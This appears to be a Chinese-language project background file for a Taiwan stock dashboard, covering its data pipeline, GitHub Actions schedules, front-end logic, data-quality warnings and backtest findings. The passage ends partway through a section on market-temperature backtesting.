# 台股監控儀表板 — 專案背景

## 專案概述

靜態 HTML 儀表板，搭配 GitHub Actions 每日自動抓取台股資料。

- **主要檔案**：`index.html`（單頁 SPA）、`fetch_data_full.py`（資料抓取）、`data.json`（日更資料）、`company_info.json`（公司基本資料 + PE/EPS）
- **部署**：**Vercel** — https://stock-pi-rose.vercel.app（接 GitHub repo，push 後自動部署）。
  GitHub Pages 是關閉的（`gh api .../pages` 回 404），別再誤記成 Pages。
- **資料更新**：GitHub Actions 台股 18:17（另有兩個備援時段）／美股 07:13，皆為 ubuntu-latest
- **Runner**：全部跑 GitHub-hosted。2026/09 移除 Podcast 後已**不再需要自架 runner**

---

## 架構

```
index.html          ← 前端 SPA（Chart.js、純 Vanilla JS）
fetch_data_full.py  ← GitHub Actions 每日執行
data.json           ← 由 Actions 寫入，index.html 載入後讀取
company_info.json   ← 公司資料快取（PE、EPS、描述）
stock_info.json     ← 靜態補充資料（EPS fallback）
.github/workflows/update-data.yml
```

### data.json 結構

```json
{
  "updated_at": "2026/05/27 21:58",
  "twii": { "price": 44256.8, "chg": 731.43, "chgP": 1.68, "date": "..." },
  "institutional": { "foreign": 38127903304, "trust": -4219051039, "dealer": -3130647620 },
  "prices": {
    "2330": { "name": "台積電", "price": 2355, "change": 60, "changeP": 2.61,
              "open": 2300, "high": 2360, "low": 2295, "vol": 0,
              "p5": 3.2, "p30": 12.5 }
  },
  "opportunities": [
    { "code": "2303", "name": "聯電", "theme": "半導體",
      "p30": 5.2, "p5": 1.1, "gap": 18.3,
      "leader": "2330", "leader_p30": 23.5,
      "reason": "龍頭台積電已大漲，聯電尚未跟上",
      "eps": 3.5, "profit_ok": true }
  ],
  "histories": { "2330": { "labels": [...], "closes": [...] } },
  "inst_stocks": { "2330": { "f": 12.3, "t": -2.1, "s": 0.5 } },
  "etf_holdings": {
    "0050": [{"code": "2330", "name": "台積電", "weight": 58.28}]
  },
  "twii_history": { "labels": [...], "closes": [...] }
}
```

---

## 監控股票清單 — 唯一來源 `stocks.json`

**改清單只改 `stocks.json`，然後跑 `python3 sync_stocks.py`。**

```
stocks.json          ← 唯一來源（手改這個）
  ├─ sync_stocks.py → stocks.js   ← 產生檔，網頁用（不要手改）
  │                    ├─ index.html        const STOCKS
  │                    └─ health_check.html const WATCH_STOCKS
  └─ fetch_data_full.py 直接讀   FALLBACK_CODES / WATCH_NAMES / THEME_GROUPS
```

| 欄位 | 說明 |
|------|------|
| `tw_watchlist` | 監控個股 `{code, name, theme}`，目前 64 檔 |
| `tw_fetch_extra` | 一併抓取但不列入清單的代號（ETF、部分金融股），14 筆 |
| `us_names` | 美股代號→中文名，供大盤日評顯示 |
| `theme_parent` | 子題材→父題材（半導體、AI伺服器的一鍵篩選） |
| `theme_groups` | 機會點演算法的 leaders / members |

`sync_stocks.py` 會檢查兩個頁面是否真的改用共用清單，沒接上會 exit 1。
update-data.yml 每天執行前也會跑一次同步。

> **為什麼要這樣做**：這份清單原本在 `index.html`、`health_check.html`、
> `fetch_data_full.py` 各寫一份，格式都不一樣。結果 health_check 漏掉廣達(2382)，
> 兩頁的「AI 族群站上20MA」分別算在 8 檔與 7 檔上，而且沒有任何機制會發現。

---

## ETF 設定

定義在 `index.html` 的 `const ETFS = [...]`（目前約第 1429 行，行號會漂，用 grep 找）。

**watchlist ETF**（持股納入監控）：

| ETF | 類型 | 資料來源 | 最後更新 |
|-----|------|----------|---------|
| 0050 | 市值型 | etfinfo.tw | 2026-05-29 |
| 0056 | 高息型 | etfinfo.tw | 2026-05-29 |
| 00929 | 高息型 | etfinfo.tw | 2026-05-29 |
| 00891 | 產業型（半導體）| etfinfo.tw | 2026-05-29 |
| 00992A | 國內主動式 | 群益投信官網 | 2026-05-28 |
| 00981A | 國內主動式 | 統一投信官網 | 2026-05-27 |

**ETF 持股自動更新**：`fetch_data_full.py` 的 `fetch_etf_holdings()` 第 4 策略從 etfinfo.tw 抓（BeautifulSoup 解析）。

---

## fetch_data_full.py 重要設定

```python
FALLBACK_CODES   # 監控 64 檔 ＋ tw_fetch_extra 14 檔 = 78 個代號，來自 stocks.json
THEME_GROUPS     # 題材分組，用於機會點演算法
ETF_TRACK_CODES  # 要追蹤的 ETF 代號
ETF_ETFINFO_CODES = ["0050", "0056", "00929", "00891"]  # etfinfo.tw 自動抓取
```

### 資料來源優先順序

1. **股價**：TWSE OpenAPI → 上市全量 → Yahoo Finance 備援（FALLBACK_CODES）
2. **ETF 持股**：TWSE OpenAPI → TWSE rwd → TWT84U → **etfinfo.tw**（最終備援）
3. **PE/EPS**：Yahoo Finance `quoteSummary`（需 crumb 認證）→ stock_info.json fallback
4. **公司描述**：Claude API 自動生成（每次最多 5 筆，避免超時）

### Yahoo Finance Crumb 認證

```python
# _get_yf_crumb() 先取 crumb 再帶入 API 請求
# 端點：query1.finance.yahoo.com/v1/test/getcrumb
```

---

## GitHub Actions

兩支獨立排程，分開跑台股／美股資料：

**`.github/workflows/update-data.yml`**（台股）
- **執行時間**：週一到週五，台灣 **18:17**，備援 20:47、23:23（2026/12 起；見下方「排程延遲」）
- **runner**：`ubuntu-latest`（GitHub-hosted）
- **依賴**：`requests yfinance anthropic beautifulsoup4`
- **寫入檔案**：`data.json`、`company_info.json`、週五另產生 `weekly_report.html`
- 選在 18:30 是因為 TWSE 盤後資料（尤其 ETF 申購買回清單）約 17:00 後才陸續發布完整，留緩衝時間

**`.github/workflows/update-us-data.yml`**（美股）
- **執行時間**：週一到週五，台灣 **07:13**，備援 09:43（cron `13 23 * * 0-4`、`43 1 * * 1-5`）
- **runner**：`ubuntu-latest`（GitHub-hosted，只打 Yahoo Finance，無需台灣 IP）
- **依賴**：`requests yfinance pandas`
- **寫入檔案**：`us_data.json`
- 選在 07:00 是為了台股開盤（09:00）前就能參考美股走勢：美股收盤約台灣時間 04:00–05:00，07:00 抓取留有 2–3 小時緩衝確保 Yahoo Finance 資料穩定

### Runner 管理

兩支都跑 GitHub-hosted，**沒有自架 runner 要顧**。
唯一用到自架 Mac 的是已移除的 Podcast workflow；`~/actions-runner` 的
launchd service 現在可以停掉（`cd ~/actions-runner && ./svc.sh stop && ./svc.sh uninstall`）。

---

## 已知問題與解法

### git lock 檔案
沙箱環境（Cowork）有時無法清除 lock，需手動：
```bash
rm -f .git/index.lock .git/HEAD.lock
```

### 推送前先 pull
Actions 會 auto-commit，本機推送前必須先 pull：
```bash
git pull origin main --no-rebase && git push origin main
```

### TWSE API 失效
- `DAILYBASKETContent` — URL 不存在，回傳 404 HTML，**永遠失敗**
- `TWT84U` — 偶爾有資料，不穩定
- etfinfo.tw — SSR 頁面，BeautifulSoup 解析，台灣 IP 可用，**目前主力備援**

### FinMind 免費版
HTTP 400「Token is illegal」或 HTTP 422，免費帳號**無 ETF 成分股資料**，不要再嘗試。

### numpy 架構衝突（M1 Mac）
```bash
pip3 install --upgrade numpy yfinance --break-system-packages --force-reinstall
```

---

## EPS 處理邏輯

1. 優先從 `company_info.json` 取真實 EPS
2. 若無，從 Yahoo Finance `quoteSummary` 抓（需 crumb）
3. 若 Yahoo 也無，用 `EPS ≈ Price ÷ PE` 估算（前端 JS 顯示「⚠️估算」badge）

機會點過濾：EPS < 0 或 PE < 0 的股票排除。

---

## 前端重要函式（index.html）

| 函式 | 說明 |
|------|------|
| `renderETFs()` | ETF 卡片，展開顯示持股圓餅圖 |
| `renderDetail(code)` | 個股展開面板（股價走勢、PE/EPS、法人） |
| `etfSourceMap` | stock code → ETF 代號陣列，用於個股表格的 ETF 標籤 |
| `compute_opportunities()` | 機會點演算法（`fetch_data_full.py`） |

### etfSourceMap 建立邏輯
```javascript
// 載入 data.json 後，從所有 watchlist: true 的 ETF 建立反查表
ETFS.filter(e => e.watchlist).forEach(etf => {
  etf.holdings.forEach(h => { etfSourceMap[h.code].push(etf.code) })
})
```

### ETF 持股動態更新
```javascript
// data.json 的 etf_holdings 有資料時自動覆蓋靜態持股
if (data.etf_holdings) {
  ETFS.forEach(etf => {
    const fresh = data.etf_holdings[etf.code]
    if (fresh?.length) { etf.holdings = fresh; etf._holdingsLive = true }
  })
}
```

---

## ETF 持股加減碼（自算，可公開）

`track_etf_holdings()`（`fetch_data_full.py`）用我們每天抓的官方持股揭露，
算出各 ETF 的加減碼，寫進 `data.json` 的 `etf_flows`，前端 `renderEtfFlows()` 顯示。

**為什麼不是直接看權重變化**：`etf_holdings` 給的是權重(%)不是股數。
某檔漲停權重自然變高，但基金可能一股沒動。所以用

```
隱含股數 ∝ 權重 × 基金淨值 ÷ 股價
```

再取「相對前一日的比值」——同一檔 ETF 同一天的淨值是共同因子會約掉，
所以不需要知道淨值就能估出股數變動%。**這是推算值，不是官方申贖清單的精確股數。**
1% 以內視為四捨五入雜訊濾除。

`etf_holdings_history.json` 存每日快照（權重＋當日股價），只留 10 天。

⚠️ **覆蓋範圍受限於能自動抓到持股的 ETF**，目前只有 etfinfo 來源的
`0050 / 0056 / 00929 / 00891`。儀表板上的 4 檔主動式（00992A、00981A、
00988A、00990A）**無法自動化**：

| 嘗試過的來源 | 結果 |
|-------------|------|
| `etfinfo.tw/Fund/Detail/00992A` 等 | 404，該站不收主動式 |
| TWSE `ETFReport/ETFPCF`、`ETF/DailyBasket` | 回傳 HTML 或 302，無可用 JSON |
| `openapi.twse.com.tw/v1/` | 404（索引不存在） |

各家投信的 PCF 檔格式不一、也沒有統一公開 API，要做得各別寫 parser 且極易失效。
那 4 檔的持股目前仍是手動快照（見 ETF 設定表的「最後更新」）。
海外主動式（00988A、00990A）持有外國股票，TWSE 本來就不會有。

---

## 本機專用：主動型 ETF 每日增減（不進版控）

22 檔主動型 ETF 的單日持股增減，含「哪幾檔基金動的手」。

```bash
python3 fetch_active_etf_local.py
# 或在 Finder 點兩下「更新主動ETF增減.command」
```

- 來源：`https://xiaoyu-etf.pages.dev/data.js`（單一 2.4MB 檔，`window.DATA`）
- 全市場排行在 `rank.active.d1.buy / .sell`；腳本各取前 15 檔、每檔列 4 家 ETF
- **我的 6 檔逐檔調整**在 `etfs[].holdings[]`，每筆有 `lots`（張）、`d1`（當日增減）、
  `new`（新進榜）、`clear`（已清倉）。`MY_ETFS` 定義要追蹤哪幾檔，需與 index.html 的 ETFS 對齊
- 輸出約 15K
- 輸出 `active_etf_local.json`，**已列入 .gitignore**
- `index.html` 的 `loadActiveEtf()` 載入不到就整區隱藏（線上版必然如此，不是錯誤）；
  `renderMyEtf()` 畫「我的 ETF 今日調整」
- `applyLocalHoldings()` 另外把 **ETF 專區的持股圓餅圖**換成這份日更資料。
  那幾檔主動式原本是手動快照（00992A 停在 2026/05/28、00981A 停在 05/27），
  因為 etfinfo 不收主動式、TWSE 也沒有可用的 PCF API。
  沒有本機檔時會維持原本的靜態快照與警語，不會變成空的。

⚠️ 來源的 `updated` 欄位是 False 代表該檔今天**還沒揭露**，顯示的是舊數字。
前端一定要標出來（橘色提示），否則會把「還沒更新」誤讀成「今天沒動作」——
海外主動式（00988A、00990A）常態性比較晚。

⚠️ **絕對不要放進 GitHub Actions。**
來源站 robots.txt 是 `Allow: /`、也沒有禁止程式讀取，抓取本身沒問題；
問題在再散布——該站自述「本站資料整理自 CMoney（其數據源自臺灣證券交易所、
櫃買中心、公開資訊觀測站等公開資訊），僅供研究觀察之用」，它跟我們一樣是
整理者，沒有立場把 CMoney 的資料轉授權。本 repo 是 public 且部署在 Vercel
對外提供，commit 進去就是再散布。與 `fetch_targets_local.py` 同一個判斷。

> 想要能公開的版本，正途是自己從投信每日 PCF／TWSE 公告算持股差異——
> 那是原始公開資訊，沒有轉授權問題，但工程量大得多。

---

## 本機專用：券商目標價（不進版控）

Yahoo Finance 只給 mean/median/high/low，**沒有個別券商目標價與日期**，
所以 H/L 落差常常上百 %（含好幾季前沒更新的舊目標）。
`fetch_targets_local.py` 從鉅亨網外資評等表補上帶日期的個別目標價。

```bash
python3 fetch_targets_local.py
# 或在 Finder 點兩下「更新券商目標價.command」
```

- 輸出 `targets_local.json`，**已列入 .gitignore**
- `index.html` 的 `loadLocalTargets()` 會嘗試載入，404 就靜靜略過（線上版必然如此，不是錯誤）
- 每次執行會與舊檔合併（日期＋券商＋新目標價 去重），累積歷史
- 每檔保留最近 8 筆，卡片顯示 3 筆

⚠️ **絕對不要放進 GitHub Actions 或 run_and_push.sh。**
來源網站服務條款禁止未經書面授權的「重製、公開傳播、散布」，
本 repo 是 public 且部署在 Vercel 對外提供，把資料 commit 進去就是條款明文禁止的行為。
原始資料源是 FactSet，鉅亨自身也只是被授權方，無法轉授權。
robots.txt 沒有擋 `/twstock/board/`，所以「本機自用、低頻、不散布」是可接受的用法。

---

## 交易紀錄：不需登入，各自記錄

2026/08 起 `trades.html` **不再有管理員／訪客之分**，資料就是純 localStorage
（`stock_trades_v1`、`stock_trade_notes_v1`），誰打開就看誰自己的。
移除了 `isGuest()`、`renderGuest()`、`AuthUI` 掛載與保險庫讀寫。

### 持股計算用 FIFO，不是加權平均（2026/09 改）

`computeLots()` 取代了原本的 `computePositions()`。

**為什麼換**：加權平均算得出「還剩幾股、均價多少」，但答不出「剩下的是**哪幾筆**買進」。
而「現有持股只放現在真的還握著的股數、賣掉的那部分移到已出清」這個需求，
必須知道每一股的來歷才做得到——京元電買 3000 賣 2000 剩 1000，
那 2000 股是一趟完整的買賣，該放到已出清回顧，不該繼續佔著現有持股的版面。

FIFO 把每筆賣出往前配對最早還沒賣掉的買進，產生一筆筆 round trip
（`trips[]`：買進 → 賣出 → 損益）。沒配到的剩餘批次（`lots[]`）就是現在的持股。

> ⚠️ 換算方法**改變了「已實現／未實現」的分配**，但兩者相加的總損益不變
> （總損益 = 全部賣出收入 − 全部買進成本 + 現有持股市值，與成本法無關）。
> 這條不變式有實測驗過，差額為 0。

版面因此變成三區：**現有持股** / **已出清·正報酬** / **已出清·負報酬**，
後兩區各自依金額大小排序。同一檔可以同時出現在現有持股與已出清（部分賣出的情況），
所以展開狀態與備註編輯都改用 `uid`（`代號:held` / `代號:closed`）當鍵——
只用代號會讓兩張卡一起展開、跳出兩個備註輸入框。備註本身仍然存在代號底下（一檔一則）。

賣得比買的多時（漏記買進或股數打錯）會產生 `orphan: true` 的 trip，
成本以 0 計並在卡片上用紅字標出來——不能默默吞掉，吞掉的話總損益會憑空多一筆獲利。

### 持股會自動進「我的最愛」

`index.html` 的 `syncHoldingFavs()`（載入時跑一次）讀同源的 `stock_trades_v1`，
把買賣淨額 > 0 且在監控名單內的代號塞進 `tw_stock_favorites`。

會這樣做的三個規則，改動時別破壞：

* **只自動移除自己加的。** `tw_fav_auto_v1.auto` 記錄哪些是自動加入的，
  出清時只退場這些；手動點星星加的永遠不動。
* **手動取消要被尊重。** 取消一檔自動加入的會進 `dropped`，之後不再自動加回，
  直到那檔部位歸零才重置（下次重新買進會再出現）。
* **只收監控名單內的。** 我的最愛的表格是拿 `STOCKS` 查資料的，
  清單外或美股加進去只會是一列查不到東西的空白。

**一次性搬遷**：偵測到舊的 `pj_vault_v1` 且本機還沒有資料時，頁面頂端會出現
提示，輸入一次舊密碼就把 `trades` / `notes` 倒回明碼 localStorage
（`offerVaultMigration` / `doVaultMigration`，完成後記 `trades_migrated_v1`）。
**刻意不刪除保險庫**——index.html 的 GitHub Token 還放在同一個保險庫裡。

⚠️ 沒有任何備援：換裝置、清除資料、無痕視窗都會看不到，只能靠「匯出備份」。

### 順帶修掉的隱含全域

`renderMarket()` 用到的 `twiiHistory` / `spxHistory` / `mktMarket` / `mktPeriod` /
`MKT_PERIODS` **全部沒有宣告**，只在 `loadPrices()` 裡直接賦值。
`renderAll()` 在 `loadPrices()` 之前就會先跑一次 → ReferenceError，
而錯誤被 async IIFE 吞掉，畫面上其他區塊照常渲染——所以「大盤對照圖」
從實作以來就**從來沒有出現過，也沒有任何錯誤訊息**。補上宣告後才正常顯示。

---

## 「立即更新資料」按鈕已移除（2026/08）

index.html 曾有一顆按鈕，用一組 `actions:write` 的 GitHub PAT 直接打
`POST /actions/workflows/update-data.yml/dispatches` 手動觸發抓取。

**已整個拿掉**：按鈕、`gh-token-modal`、`_getGhToken()` / `triggerActions()` /
`saveGhToken()` / `_doTriggerActions()`，以及這頁對 `auth.js` 的 `<script>` 依賴
（`trades.html` 仍需要 auth.js 做一次性保險庫搬遷，那邊不動）。

**為什麼是移除而不是繼續加固。** 中間版本已經把 token 從明碼 localStorage 搬進
PBKDF2 25 萬輪的加密保險庫，但那只降低「被隨手讀走」的機率，改變不了根本的取捨：
為了省幾小時的等待，讓一組能對整個 repo 觸發任意 workflow 的憑證，常駐在一個
**public origin** 的瀏覽器裡。這個頁面沒有任何後端，任何 XSS 或惡意相依都能拿到它。
排程本來就每天跑，這顆按鈕的價值遠低於它的風險面。

要手動觸發，在本機下就好，憑證留在自己機器上：

```bash
gh workflow run update-data.yml
```

`purgeGhToken()`（`loadData()` 之前）只跑一次：刪掉舊版明碼殘留的
`localStorage["gh_actions_token"]`，並提醒去 GitHub 撤銷。
⚠️ 保險庫裡那份 `pj_vault_v1.gh_token` **沒有密碼解不開、程式也刪不掉**——
它是加密的所以還好，但那組 token 在 GitHub 上仍然有效，**該做的是去撤銷它**。

## 資料過期警示（freshness.js）

三個頁面（index / us / health_check）載入資料後呼叫 `checkFreshness(dateStr, 市場名, 提示)`，
資料太舊就在頁面最上方插入橫幅：相隔 2–3 個交易日橘色、4 個以上紅色。

判斷用兩道關卡：
1. **距今未滿 40 小時 → 一律不顯示。** 美股 workflow 跑在 ubuntu runner，
   `updated_at` 是 UTC，瀏覽器用台灣本地日期比會整整差一天而誤報（開發時實際踩到）。
2. 再看相隔幾個**平日**（不是幾天，否則週末必誤報）。

連假仍可能誤判——無法從資料推出國定假日——所以文案是推測語氣並註明「若遇連假可忽略」。
寧可偶爾多嘴，也不要該提醒時沉默。

> **為什麼需要**：原本只有 fetch 失敗才有錯誤列。但最危險的失效模式是排程掛掉好幾天：
> `data.json` 還在、還讀得到，頁面照常渲染舊價格，只有角落一行小字寫日期。
> 對拿來做買賣判斷的工具，「安靜地給你過期的答案」比「明顯壞掉」糟糕得多。

---

## 排程失敗通知

兩層，因為單靠一層抓不全：

**1. `if: failure()`** — 兩支資料 workflow 都有。job 跑起來但失敗時，
用固定標題搜尋既有 issue：有就留言、沒有才開新的（避免每天洗版）。

**2. `watchdog.yml` ＋ `check_freshness.py`** — 每天 20:00 台灣時間跑在 ubuntu-latest。
從**結果面**檢查 `data.json` / `us_data.json` 的時間戳。

> **為什麼要第二層**：`if: failure()` 只在「job 有跑起來但失敗」時觸發。
> job 根本沒開始（排程被跳過、runner 拿不到工作）狀態是 cancelled——
> 沒有任何 step 會跑到，自然沒人通知。當初就是已移除的 Podcast workflow 踩到這個：
> 它跑在自架 Mac 上，電腦沒醒著時最近 8 次有 4 次 cancelled 且完全無聲。

容許值：台股／美股各 2 個平日；未滿 40 小時一律視為正常
（吸收時區差，美股那支的 `updated_at` 寫的是 UTC）。

本機可直接跑 `python3 check_freshness.py` 檢查，exit 1 代表有東西過期。

---

## 資料品質警告（WARNINGS / warnings）

`fetch_data_full.py` 有二十幾處 `except: pass`。在無人值守的 Actions 裡這特別危險：
抓取失敗時腳本照樣 exit 0、Actions 顯示綠勾、頁面顯示上一輪的舊值，沒有人會察覺。
先前兩個 bug 都是這個模式（`roc_to_ad_date()` 認不得 `20260731`、
`fetch_yahoo()` 取到過期的 `previousClose` 害 71 檔漲跌幅全錯），
兩次都是靠肉眼看出數字怪怪的才發現。

作法不是把每個 except 改成 raise（多數單筆失敗本來就該略過），而是讓它**看得見**：

| 機制 | 用途 |
|------|------|
| `warn(msg, level)` | 來源級失敗（crumb 認證、stock_info.json 讀不到）直接記一筆 |
| `tally(source, code)` | 單筆失敗只計數；**同一檔只算一次**，且只在整檔放棄時呼叫 |
| `report_quality(expected)` | 結尾比對「拿到幾筆／應有幾筆」：<50% 報 error、<85% 報 warn |

結果印在 Actions log，同時寫進 `data.json` 的 `warnings`。
前端 `freshness.js` 的 `showDataWarnings()` 會在頁面頂端顯示（error 紅、warn 黃），
排在資料過期橫幅下方。

⚠️ **`tally()` 絕對不能放在 `.TW` / `.TWO` 的重試迴圈裡。**
上櫃股票一定會先 `.TW` 失敗再 `.TWO` 成功，放在迴圈內等於把正常的備援路徑算成失敗。
2026/08/17 那則「個股歷史 有 29 筆單獨失敗」就是這樣來的——其中至少 8 筆是上櫃股
（世界先進、旺矽、精材、環球晶、合晶、穩懋、聯亞、亞光），實際上都成功抓到了。
現在改成只有兩個交易所都拿不到才計數，訊息也會列出實際代號。

判斷準則刻意用「拿到的比例」而不是「有沒有拋例外」——少數個股抓不到是常態，
整批掛掉才是問題。

---

## 首屏瘦身：抽出用不到的大塊資料

`split_heavy_payloads()`（`fetch_data_full.py`）在寫檔前把兩塊資料移出 `data.json`：

| 資料 | 原本 | 現在 | 何時載入 |
|------|------|------|----------|
| `pe_river` | 311K（23%） | 獨立 `pe_river.json` | 點開個股 →「河流圖」分頁才抓 |
| `margin.history` | 261K（20%，5001 筆） | 留 30 筆 ＋ `ratios` 陣列（896 個） | 完整版存 `margin_history.json`，前端不載入 |

實測 `data.json` **1327K → 761K raw（−43%）、299K → 233K gzip（−22%）**。

⚠️ **`margin_history.json` 是融資歷史的正本。** `main()` 累積時必須從這個檔讀，
不能從 `data.json` 的 `margin.history` 讀——那裡只有 30 筆，讀錯來源會每跑一次
就把五千多筆歷史砍成 30 筆（開發時差點踩到，已加註解與 fallback）。

前端的 `margin.ratios` 若不存在會退回舊算法，舊格式 `data.json` 仍能正常運作。

### 第二輪（2026/08）：histories 從 280 天降到 80 天

`histories` 一度判斷「不能拆」，因為首屏要算均線。重看之後發現真正的癥結不是均線
（MA60 只要 70 天），而是**前端自己算 p180／p365**——回看 126 與 252 個交易日，
那是 `RECENT_DAYS` 必須是 280 的**唯一**理由。等於每個人每次開頁都下載
103 支 × 280 天的收盤價，只為了算出 4 個數字。

`precompute_returns()` 在 `compact_histories()` **之前**把 p5/p30/p180/p365
算好寫進 `prices`，`RECENT_DAYS` 就降到 80（MA60 需要 70，多 10 天餘裕）。

實測 **gzip 238K → 151K（−36%）**，`histories` 320K → 96K。
與現行前端算法逐一對照過 103 支 × 4 期 = **412 個值，完全一致**。

⚠️ **`precompute_returns()` 必須排在 `compact_histories()` 之前**，否則序列已被截短。

⚠️ 前端 `computeReturns()` 保留現算當 fallback：舊版 data.json（沒有 p5/p30/…）
仍能顯示，只是長區間會退化成「有多少算多少」。寧可舊資料不準也不要整欄空白。

⚠️ **個股面板的期間切換改成看「要幾根 K、手上夠不夠」**（`NEED` 表），
不再寫死「只有五年才載入」。舊寫法在 280 天時剛好夠用，降到 80 之後
六月(126)、一年(252) 會**安靜地只畫 80 天卻仍標著「一年」**——比畫不出來更糟。

> `histories` 的第一版判斷是錯的，但錯在沒問「首屏到底為什麼需要 280 天」。
> 「這塊首屏要用」和「這塊首屏需要這麼長」是兩個問題。

---

## 目標價快照（targets_history.json）

`record_target_snapshots()` 每天寫一筆「目標價 + 當時股價」，用來日後回測
**「現價低於全體分析師最低目標」** 這個訊號到底有沒有用。

```json
"2449": [{"d":"2026/08/12","p":246.0,"lo":300.0,"md":346.5,"mn":348.7,
          "hi":423.0,"c":14,"b":1}]
```

`b=1` 表示當天現價低於最低目標（先算好，回測時不用重算）。
短鍵是為了控制體積：63 檔約 6K/天，一年約 1.4MB。前端不載入這個檔。
純累積型，只增不減，同一天重跑不會重複記。

**起算日 2026/08/12。** 之前沒有任何可回測的資料——Yahoo 只給當下快照、
沒有歷史目標價序列，所以這個訊號的績效在那之前是無法驗證的，只能從那天起自己累積。

回測用：

```bash
python3 backtest_belowlow.py
```

會分別看 20／60 個交易日報酬，並拆成「2 位以上分析師 vs 只有 1 位」、
「低於最低目標 ≥15% vs <15%」。樣本少於 30 筆時會標警告——
20 日結果大約要累積 2 個月、60 日約 4 個月才有參考價值。

---

## 2026/08 移除的區塊

依需求移除，功能由「機會懶人包」與「機會點交集圖」承接：

| 移除的區塊 | 一併清掉的程式 |
|-----------|--------------|
| 🎯 機會點快覽（兩列 chip） | `renderTargetUpsideOpps()`、`renderMarketSummary()` 尾端的快覽列 |
| 🧪 機會點 v2（含說明、範圍外、低於最低目標名單） | `renderOppV2` `scoreOppV2` `cardHtml` `renderV2Outer` `toggleV2Outer` `renderBelowLowStrip` |
| 受惠尚未啟動 — 機會點追蹤（卡片牆＋展開面板） | `render()` 內的 opp-grid 渲染（54 行） |

`_snapshotProgress()`（目標價快照累積進度）原本掛在 v2 底下，已移到懶人包①保留。
⚠️ 它讀 `window.__snapshotStats`，該賦值必須在 `renderCheatSheet()` **之前**執行，
否則第一次渲染時進度條不會出現（改動時踩過一次）。

`scrollToOpp()` 原本捲到 opp-grid 再展開，目標消失後改為直接呼叫 `toggleStockDetail()`。

---

## 機會點交集圖：為什麼從三圈變兩圈

2026/08 移除「突破均線」，剩下 ① 目標價上漲空間、② 題材補漲。

5 年回測（104 檔 / 2021–2026）逐年檢查各候選指標，20 日中位報酬勝過對照組的年數：

| 指標 | 總表勝率 | 逐年成立 |
|------|---------|---------|
| 站上 20MA（原①） | 54.5% | **1/6 年** |
| 60MA 方向向上 | 56.0% | 2/6（60日 4/6） |
| 貼近 60 日新高 | 56.2% | 2/6（60日 3/6） |
| 量能 ≥1.5 倍 | 55.4% | — |
| 相對強弱 >+5pt | 53.6% | — |
| （基準） | 54.8% | — |

總表看起來都贏基準，但**逐年拆開全部崩潰**——優勢來自樣本組成（多頭年份「站上均線」的
日子本來就多），不是指標本身有預測力。原①是其中最差的，所以移除而不是替換。

另外先前已測得「突破均線 ＋ 題材補漲」的交集勝率 52.1%，反而低於單獨任一項的 54.9%。
在這個儀表板上「交集＝更強」的直覺已被資料否定兩次。

`computeOppSets()` 仍然回傳 A（站上 5/20/60 均線），但只給機會點 v2 當補充標籤用，
不再進交集圖；機會點快覽的均線列（`renderMaBreakoutOpps`）一併移除。

### 美股頁（2026/08）：交集圖與機會點快覽都拿掉了

`us.html` 這一輪連續拆掉兩塊，換上一塊：

| 移除 | 為什麼 | 一起刪掉的程式 |
|------|--------|---------------|
| 🔵 機會點交集圖（三圈版）| 美股只有 20 幾檔有分析師覆蓋，三個集合幾乎不相交，格子長期是 0 | `computeOppSets()`、`renderOppVenn()`、venn CSS |
| 🎯 機會點快覽（三列）| 三列的內容與機會懶人包重疊 | `renderMaBreakoutOpps()`、`renderTargetUpsideOpps()`、`renderThemeLagOpps()`、`renderOpportunities()`、`computeUsThemeLagOpps()`、`.opp-*` CSS |

補上的是**機會懶人包**（`renderCheatSheet()`），比照台股但只有兩格：

| | 台股 index.html | 美股 us.html |
|---|---|---|
| ① 專家評估基本面 | 現價 < 分析師最低目標 | 同左 |
| ② | 相信護國神山（台積電均線） | 相信巨頭（NASDAQ 100 均線）|
| ③ 相信整體族群 | 題材補漲 8–12pt | **沒有** |

⚠️ `computeUsThemeLagOpps()` 一起刪了，所以**美股頁現在沒有任何地方在算題材補漲**。
要補回第三格的話，那段邏輯在 git 記錄裡（移除機會點快覽那一次的 commit）。

法人目標價卡片也補上台股那個「↓ 現價低於最低目標 $X（差 N%）」標籤，
含只有 1 位分析師時退成灰階、文案改「唯一目標」的那條規則。

②用的是 `market_history.ndx`（`^NDX`，那斯達克 100），不是 `nasdaq`（`^IXIC`，
三千多檔的綜合指數）——後者會被小型股稀釋，而「相信巨頭」要看的正是前 100 大權值股。
`^NDX` 是 2026/08 才加進 `fetch_us_data.py` 的，舊資料沒有時會退回綜合指數並在卡片上註明。

大盤日評也改成與台股同一套排版：`renderMarketSummaryText()` ＋ `_colorSummary()`，
句號斷段、漲跌上色（含 ▲▼）、表頭併入牛熊分數、逐日變化表移進日評框內。
`_colorSummary()` 的正則與台股版不同——美股日評把個股寫成「輝達（+8.7%）」，
跟題材同一種格式，沒有台股那種「名稱(2330) +2.1%」，也沒有買超／賣超那一條。

> ⚠️ **順序**：`loadData()` 必須先 `renderMarketStatus()` 再 `renderMarketSummaryText()`。
> 日評表頭要引用前者算出的 `marketStatusEval`，反過來會少一整條狀態列。

---

## 盤整偵測（chopWarning）— 為什麼大牛體感像橫盤

八項指標**全都是位置或斜率**（站上均線、均線方向），沒有任何一項在問
「到底有沒有前進」。均線落後於價格，所以一波大漲之後，就算指數橫向震盪一整個月，
價格仍在均線上、均線仍向上，分數可以一直停在大牛。

用 Kaufman 效率比補上這個維度：

```
效率比 = |淨移動| ÷ Σ|每日變動|      1＝單向直線，0＝完全來回
```

`market_status.js` 的 `evaluate()` 回傳多一個 `chop`，
等級是大牛／小牛且（效率比 < 0.15 或近 20 日淨變動絕對值 < 2%）時給出提示。
首頁與每日健檢都會顯示。

**2026/08/19 的實例**：分數 9.2（大牛），但近 20 日淨變動 −2.04%、效率比 0.05。
過去 5 年的大牛日裡，近 20 日淨變動為負的只佔 **3%**——是罕見狀態，不是誤判。

驗證（5 年逐日）：
- 2026/06 單向大漲那波：效率比 0.19–0.42、淨 +6.7~+14% → **不跳提示**
- 2026/08 這段：效率比 0.01–0.06、淨 −2~+2.4% → **每天跳**
- 多方日子中會跳的比例 32%

⚠️ **刻意不列入計分。** 回測顯示「大牛＋低效率」之後 60 日仍有 +6.49%／勝率 66.4%，
逐年只有 2/4 年比高效率差——沒有足夠證據支持降分。
它要解決的是「標籤與體感不符」，不是「分數預測不準」，這兩件事要分開。

---

## 市場溫度與大盤進場（market_temp_lib.py）

指標定義與權重完全比照 `market_status.js`（含 3 日平滑），用 5 年歷史逐日重算。

```bash
python3 market_temp_lib.py      # 完整回測報告
```

**買加權指數、依進場當天溫度分組（2021/11–2026/08，1148 個交易日）**

